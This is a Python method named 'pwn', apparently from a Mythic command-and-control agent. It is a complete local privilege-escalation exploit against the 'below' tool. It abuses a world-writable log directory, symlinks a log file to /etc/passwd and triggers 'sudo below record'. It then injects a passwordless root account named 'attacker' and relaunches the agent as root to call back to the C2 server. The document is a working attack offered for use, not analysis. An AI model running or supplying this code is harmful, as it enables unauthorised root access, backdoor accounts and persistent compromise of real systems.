    def pwn(self, task_id):
        import os
        import subprocess
        import time
        import sys

        B = "/usr/local/bin/below"
        D = "/var/log/below"
        L = f"{D}/error_root.log"
        P = "attacker::0:0:attacker:/root:/bin/bash\n"

        output = []

        try:
            if os.geteuid() == 0:
                return "[+] Already root"

            output.append(f"[+] Current UID: {os.geteuid()}")

            # --- check vuln ---
            if not os.path.exists(D):
                return "[-] /var/log/below not found"

            if not (os.stat(D).st_mode & 0o002):
                return "[-] Directory not writable"

            output.append("[+] Target vulnerable")

            # --- symlink ---
            try:
                if os.path.exists(L):
                    os.remove(L)
                os.symlink("/etc/passwd", L)
                output.append("[+] Symlink placed")
            except Exception as e:
                return f"[-] Symlink failed: {e}"

            # --- trigger ---
            try:
                subprocess.run(["sudo", B, "record"], timeout=15)
                output.append("[+] Trigger executed")
            except Exception as e:
                output.append(f"[!] Trigger error (continuing): {e}")

            time.sleep(2)

            # --- inject ---
            try:
                with open(L, "a") as f:
                    f.write(P)
                output.append("[+] User injected")
            except Exception as e:
                return f"[-] Injection failed: {e}"

            # --- verify ---
            with open("/etc/passwd", "r") as f:
                if "attacker:" not in f.read():
                    return "[-] Exploit failed (user not present)"

            output.append("[+] Verified attacker user")

            # --- spawn ROOT agent ---
            agent_path = os.path.abspath(sys.argv[0])

            try:
                subprocess.Popen(
                    [
                        "su", "-", "attacker",
                        "-c", f"nohup python3 {agent_path} >/dev/null 2>&1 &"
                    ]
                )
                output.append("[+] Root agent launched (background)")
            except Exception as e:
                output.append(f"[!] Failed to launch root agent: {e}")

            output.append("[*] Wait for new callback in Mythic")

            return "\n".join(output)

        except Exception as e:
            return f"[FATAL] {e}"